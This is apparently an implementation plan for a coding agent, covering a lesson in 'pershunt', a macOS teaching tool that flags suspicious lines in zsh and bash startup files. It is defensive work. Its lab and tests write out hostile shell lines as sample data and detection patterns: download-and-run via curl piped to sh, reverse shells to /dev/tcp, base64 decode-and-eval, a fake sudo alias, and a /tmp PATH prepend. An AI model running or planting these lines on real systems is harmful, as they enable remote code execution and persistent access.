# Lesson 3 (Shell Startup Files) Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Extend pershunt to shell startup files (zsh and bash, per-user and `/etc`), reporting each *suspicious line* with what makes it suspicious and when that file runs.

**Architecture:** A finding becomes a line, not a file, so the shared `Finding` record gains an optional `detail` field for the line text. A new `check_shell.py` reads each startup file, scans non-comment lines against a set of pattern detectors, and returns one Section of per-line findings plus a per-file "writable by others" check (reusing a new `permissions.writable_by_others`). `pershunt.py` gains a `shell` check in the registry.

**Tech Stack:** Apple system Python 3.9.6, standard library only (`re`, `os`), `unittest`, zsh/bash. macOS 15 Intel.

**Spec:** `docs/superpowers/specs/2026-12-01-pershunt-design.md`

## Global Constraints

- Python 3.9.6 standard library only: no `match`, no `X | Y` hints. Standard library only.
- `pershunt` only reads. Only `lab/*.sh` changes anything, and the Lesson 3 lab touches only the user's own `~/.zshrc`, backing it up first and restoring it exactly.
- Test item marker: the comment `# pershunt-lab` on every line the lab adds.
- Tests never read or change the real system: temp files, and the writable check uses injected fake stat.
- Sample data uses placeholder paths (`/Users/alice`), never the user's real name or host.
- Tests: `unittest`, `python3 -m unittest -v` from the repo root.
- Show each test and implementation file in full in chat, tests first, and explain the choices.
- Git identity is set globally. Commit messages end with `Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>`.

## Review Focus

1. **Stock macOS must not be flagged.** Apple's `/etc/zprofile` and `/etc/profile` run ``eval `/usr/libexec/path_helper -s` ``. The `eval`/decode detector must treat an `eval` of an absolute-path command as clean, and only flag `eval` of a variable or of a decode/download substitution. (Task 3: `test_path_helper_eval_not_flagged`, plus Task 4 real `/etc` run asserting 0 findings.)
2. **A normal `source` line must not be flagged.** `. "$HOME/.local/bin/env"` (the user's real `~/.zshrc`) sources from a dotfile dir, which is normal; only sourcing from temp/shared/world-writable locations is flagged. `.local`/`.config` hidden dirs do not count. (Task 3: `test_normal_source_not_flagged`, `test_source_from_tmp_flagged`.)
3. **Comment lines never produce findings, and an inline trailing comment is ignored.** A full-line comment is skipped; the lab's ` # pershunt-lab` marker must not itself defeat detection. (Task 3: `test_comment_line_skipped`, `test_inline_marker_does_not_hide_pattern`.)
4. **A missing or unreadable file is silent, not a crash.** Most startup files don't exist; one that can't be read becomes nothing (or, if opened then fails, an `unreadable` finding), and scanning continues. (Task 3: `test_missing_files_yield_nothing`, `test_unreadable_file_continues`.)
5. **`writable_by_others` judges by group/other write, not ownership.** A user's own 0644 dotfile is fine; 0664/0666, or a root `/etc` file writable by group/other, is flagged. (Task 3 via permissions tests: `test_owner_only_write_is_safe`, `test_group_writable_flagged`, `test_world_writable_flagged`.)

---

### Task 1: Lesson 3 guide + hand lab (PAUSE)

**Files:**
- Create: `lessons/03-shell-startup.md`

The guide covers (short sections, every command explained):
1. **How zsh startup files chain**, and the bash equivalents, with a table of *when each runs*: `.zshenv` (every zsh, even scripts), `.zprofile` (login), `.zshrc` (interactive), `.zlogin` (login, after `.zshrc`), `.zlogout` (logout); bash: `.bash_profile`/`.profile` (login), `.bashrc` (interactive). Windows ≈ a PowerShell profile; Linux ≈ `.bashrc`/`.profile` (same names).
2. **Why one line is enough to persist**, and the moves attackers make: download-and-run, decode-and-run, a reverse shell to `/dev/tcp`, overriding a command with an alias/function (e.g. a fake `sudo` that steals the password), prepending `PATH` with a writable dir to shadow real tools, sourcing a payload from a world-writable place, and background launches.
3. **Lab, by hand** (no sudo; your own files). Back up first: `cp ~/.zshrc ~/.zshrc.pershunt-bak`. Append these marked, **inert** lines (defining an alias runs nothing), then `cat` them:
   - `alias getit='curl http://example.com/x | sh'  # pershunt-lab`
   - `alias rsh='bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'  # pershunt-lab`
   - `alias sudo='sudo'  # pershunt-lab`
   - `export PATH="/tmp:$PATH"  # pershunt-lab`
   Open a new shell (or `source ~/.zshrc`) to show the file is read (the aliases now exist but do nothing on their own). Run `python3 pershunt.py --only shell` and read each flagged line. Then **restore exactly**: `mv ~/.zshrc.pershunt-bak ~/.zshrc`, and confirm with `diff` that nothing changed.
4. **Inspect the stock files**: `cat /etc/zprofile` — note Apple's own ``eval `/usr/libexec/path_helper -s` `` and why pershunt must *not* flag it (an absolute-path command, not a decoded or downloaded one). This is the lesson's "heuristics meet reality" point.
5. **Check yourself:** 5 questions (which file runs for a non-interactive script; how a fake `sudo` alias steals a password; why PATH order matters; why Apple's `eval` is safe but `eval "$x"` isn't; the bash vs zsh file names).

- [ ] **Step 1:** Write the guide.
- [ ] **Step 2:** Commit: `docs: Lesson 3 guide (shell startup files)`
- [ ] **Step 3: PAUSE.** The user does the hand lab, confirms the four lines are flagged and that `~/.zshrc` restored cleanly (`diff` shows nothing), and reports anything that differs. Fix the guide if needed, commit, then start Task 2.

---

### Task 2: `Finding.detail` + report rendering

**Files:**
- Modify: `finding.py`, `report.py`
- Test: `tests/test_finding.py`, `tests/test_report.py` (add cases)

**Interfaces:**
- Produces: `Finding` gains `detail: str = ""` (after `error`), included by `to_dict()` automatically. `report._format_finding` shows a `line:      <detail>` row when `detail` is non-empty (placed right after the `file:` row), and the text is run through the existing `_clean()` escaper.

- [ ] **Step 1: Write failing tests.**
  - `test_finding.py`: `test_detail_defaults_empty`, `test_detail_in_to_dict`.
  - `test_report.py`: `test_detail_line_shown` (a finding with `detail="alias sudo='sudo'"` and no program → output has `line:` and the text), `test_detail_escaped` (detail with a newline/ESC is escaped), `test_no_detail_no_line_row` (a normal plist finding has no `line:` row).
- [ ] **Step 2:** `python3 -m unittest tests.test_finding tests.test_report -v`. Expected: new tests fail.
- [ ] **Step 3:** Implement.
- [ ] **Step 4:** `python3 -m unittest -v`. Expected: all pass (Lessons 1–2 included).
- [ ] **Step 5:** Commit: `feat: Finding.detail field for line-level findings`

---

### Task 3: `check_shell.py` + `permissions.writable_by_others`

**Files:**
- Create: `check_shell.py`
- Modify: `permissions.py`
- Test: `tests/test_check_shell.py`, `tests/test_permissions.py` (add cases)

**Interfaces:**
- `permissions.writable_by_others(path: str, stat_fn: Callable = os.stat) -> bool`: True if the file is group-writable or world-writable (`S_IWGRP | S_IWOTH`), regardless of owner. (A user editing their own dotfile is normal; someone *else* being able to edit it is the risk.)
- `check_shell.py`:
  - Flag constants (exact strings): `FLAG_DOWNLOAD_RUN="downloads and runs code"`, `FLAG_DECODE_RUN="decodes or evals hidden code"`, `FLAG_REVERSE_SHELL="possible reverse shell"`, `FLAG_OVERRIDE="overrides a command"`, `FLAG_BACKGROUND="launches a background process"`, `FLAG_PATH="prepends PATH with an unusual directory"`, `FLAG_SOURCE="sources a file from an unusual location"`, `FLAG_WRITABLE_OTHERS="startup file is writable by other users"`.
  - `SHELL_FILES: List[Tuple[str, str, str]]` — (path-relative-to-home-or-absolute, runs_as, trigger) for the zsh set, bash set, and `/etc` set. Home files use a `{home}` placeholder filled per scan; `/etc` files are absolute with runs_as `"all users"`.
  - `analyze_line(line: str) -> List[str]`: strip a trailing ` #...` comment (split once on `" #"`); return the flags the remaining code trips. The detectors (regex, `re.IGNORECASE` where sensible):
    - download+run: `(curl|wget|fetch)\b` and a pipe into `(sudo )?(sh|bash|zsh|dash)\b`.
    - reverse shell: `/dev/(tcp|udp)/`, or `\bnc\b .* -e\b`.
    - decode/eval: `base64\b.*(-d|-D|--decode)`, `openssl\b.*\benc\b.*-d`, `xxd\b.*-r`; **or** `eval` applied to a variable (`eval\s+["']?\$`) or to a substitution containing `curl|wget|base64|echo` — but **not** `eval` of an absolute-path command (`eval` followed by `` `/`` or `$(/`), so Apple's `path_helper` is clean.
    - override: `alias\s+(NAME)=` or a function `^\s*(NAME)\s*\(\)\s*\{?`, where NAME ∈ a set of sensitive commands (`sudo ls ssh scp cd cat rm cp mv python python3 pip git curl wget ssh-add security`).
    - background: `\bnohup\b`, or the code ends in a single `&` (not `&&`).
    - PATH: a `PATH=` assignment whose value, before `$PATH`, contains a temp/shared dir (`/tmp`, `/private/tmp`, `/var/folders`, `/Users/Shared`), a relative or current-dir entry (a bare `.`, `::`, a leading `:`), or a path with no leading `/`.
    - source: a line starting with `.` or `source` whose target (quotes and `$HOME`/`~` stripped for the test) begins with a temp/shared prefix, or whose resolved target is world-writable. Hidden dirs like `.local`/`.config` are NOT flagged.
  - `scan_file(path: str, runs_as: str, trigger: str, writable: Callable = writable_by_others) -> List[Finding]`: if the file doesn't exist, return `[]`; if it exists but can't be read, return one `Finding(error=..., flags=[FLAG_UNREADABLE])` (reuse `check_launchd.FLAG_UNREADABLE`'s string value — define a local `FLAG_UNREADABLE="unreadable file"` to avoid a cross-module import). Otherwise, one finding per flagged line (`name=f"{display_path}:{lineno}"`, `detail=stripped line`, `trigger`, `runs_as`, `flags`), skipping blank and full-comment lines. Add one file-level finding with `FLAG_WRITABLE_OTHERS` (no line number, `detail=""`) when `writable(path)`.
  - `shell_section(home: str) -> Section`: key `shell`, title `Shell startup files`, a 2–4 sentence explanation (what they are, that one line persists, Windows/Linux equivalents). Scan every file in `SHELL_FILES` (home placeholder filled from `home`), concatenating findings in list order. A file-read `OSError` on the directory is not expected (these are files); let `scan_file` handle per-file errors.

- [ ] **Step 1: Write failing tests.**
  - `test_permissions.py`: `test_owner_only_write_is_safe` (0644 → False), `test_group_writable_flagged` (0664 → True), `test_world_writable_flagged` (0666 → True), `test_owner_write_only_even_if_non_root` (501/0/0644 → False — contrast with `writable_by_non_root`).
  - `test_check_shell.py` (build files in a temp dir; use a fake `writable` returning False unless asked):
    - One `analyze_line` test per flag, each asserting the flag IS present: download (`curl http://x | sh`), reverse shell (`bash -i >& /dev/tcp/10.0.0.1/9001 0>&1`), decode (`echo d | base64 -d | sh`), eval-var (`eval "$PAYLOAD"`), override (`alias sudo='...'`, and a function `sudo() {`), background (`nohup ./x &` and `./x &`), PATH (`export PATH="/tmp:$PATH"`), source-from-tmp (`. /tmp/x.sh`).
    - Negative tests (flag NOT present): `test_path_helper_eval_not_flagged` (``eval `/usr/libexec/path_helper -s` ``), `test_normal_source_not_flagged` (`. "$HOME/.local/bin/env"`), `test_plain_command_not_flagged` (`export EDITOR=vim`), `test_double_ampersand_not_background` (`a && b`), `test_comment_line_skipped` (`# curl http://x | sh`), `test_inline_marker_does_not_hide_pattern` (`alias x='curl http://x | sh'  # pershunt-lab` → download flag present).
    - `scan_file`: `test_missing_file_yields_nothing`, `test_unreadable_file_continues` (a dir where a file is expected, or an unreadable path → one `FLAG_UNREADABLE` finding), `test_per_line_finding_fields` (name is `path:lineno`, detail is the line, trigger/runs_as set), `test_writable_file_adds_file_finding` (fake writable True → a `FLAG_WRITABLE_OTHERS` finding with no line number).
    - `shell_section`: `test_section_identity` (key `shell`, title, explanation mentions a shell file and a Windows/Linux equivalent), `test_section_scans_home_and_etc` (a planted `~/.zshrc` with a bad line is found).
- [ ] **Step 2:** `python3 -m unittest tests.test_check_shell tests.test_permissions -v`. Expected: fail.
- [ ] **Step 3:** Implement. Keep detectors readable; a dict of `flag -> compiled regex` where possible, with the eval/source/PATH cases as small helper functions.
- [ ] **Step 4:** `python3 -m unittest -v`. Expected: all pass.
- [ ] **Step 5:** Commit: `feat: shell startup file checks (per-line flags)`

---

### Task 4: CLI — add the `shell` check; verify against real `/etc`

**Files:**
- Modify: `pershunt.py`
- Test: `tests/test_cli.py` (add a case)

**Interfaces:**
- `CHECKS` gains `"shell": lambda home, signer, include_system: [shell_section(home)]` (shell ignores `signer` and `include_system`). `--only shell` then works, and a plain run includes the Shell section after the launchd ones.

- [ ] **Step 1: Write failing tests:** `test_only_shell_runs_shell` (`--only shell` → the `shell` section key present, launchd keys absent), and update any test that enumerates `CHECKS` (now `["launchd", "shell"]`).
- [ ] **Step 2:** `python3 -m unittest tests.test_cli -v`. Expected: fail.
- [ ] **Step 3:** Implement.
- [ ] **Step 4:** `python3 -m unittest -v` (all pass). Then the real check on this Mac:
  - `python3 pershunt.py --only shell` → the Shell section lists the user files; `~/.zshrc`'s `. "$HOME/.local/bin/env"` is **not** flagged; the stock `/etc` files produce **zero** findings. If Apple's `/etc` trips any detector, treat it like the Lesson 2 `uucico` case: tighten the detector, add a test, and record a ruling.
  - `python3 pershunt.py --json | python3 -m json.tool >/dev/null` → valid JSON.
- [ ] **Step 5:** Commit: `feat: wire the shell check into the CLI`

---

### Task 5: Lab scripts + README

**Files:**
- Create: `lab/plant_shell_lines.sh`, `lab/cleanup_shell.sh` (`#!/bin/bash`, `set -euo pipefail`, executable)
- Modify: `README.md`

Both refuse to run as root (these are user dotfiles): if `id -u` == 0, print a message and exit 1.

`plant_shell_lines.sh`: if `~/.zshrc.pershunt-bak` already exists, refuse (a previous run wasn't cleaned up). Else `cp ~/.zshrc ~/.zshrc.pershunt-bak` (create an empty `~/.zshrc` first if none exists), then append the four marked lines from the guide. Print what was added and the backup path.

`cleanup_shell.sh`: if `~/.zshrc.pershunt-bak` exists, `mv` it back over `~/.zshrc` (exact restore) and say so. Otherwise, remove only lines ending in `# pershunt-lab` (`grep -v` to a temp file, then move into place) and say so. Never touch any line without the marker.

- [ ] **Step 1:** `bash -n` both scripts.
- [ ] **Step 2: Real run on this Mac** (no sudo; reversible). Record the sha256 of `~/.zshrc`. Run `lab/plant_shell_lines.sh`; `python3 pershunt.py --only shell` → the four lines flagged (download, reverse shell, override, PATH). Run `lab/cleanup_shell.sh`; confirm `~/.zshrc` sha256 matches the original exactly and no `.pershunt-bak` remains.
- [ ] **Step 3:** Update `README.md`: Lesson 3 row done; document the `shell` check and its flags; list the new lab scripts; note shell findings are per line.
- [ ] **Step 4:** `python3 -m unittest` (all pass). Commit: `feat: Lesson 3 lab scripts, README`

---

## Self-Review

- **Spec coverage:** the design's Lesson 3 row (shell files incl. zsh/bash/`/etc`, the per-line flags, by-hand-first) → Tasks 1, 3, 4. The `detail` field and `writable_by_others` are additive model/helper changes the spec leaves to the builder.
- **Step scan:** each code step gives a signature or exact behavior; detector bodies (regex) are the implementer's to write, guided by the Review Focus negatives (Apple `path_helper`, normal `source`).
- **Type consistency:** `shell_section(home)` matches the `CHECKS` lambda; `scan_file`/`analyze_line`/`writable_by_others` names are used consistently across tasks; `Finding.detail` is read only by `report._format_finding`.
- **Review Focus:** all five have owning tests, and #1/#2 are re-verified against the real `/etc` and `~/.zshrc` in Task 4.
- **Proportion:** one new module, one new helper, one new field; detectors are data (regex), not transcribed logic.
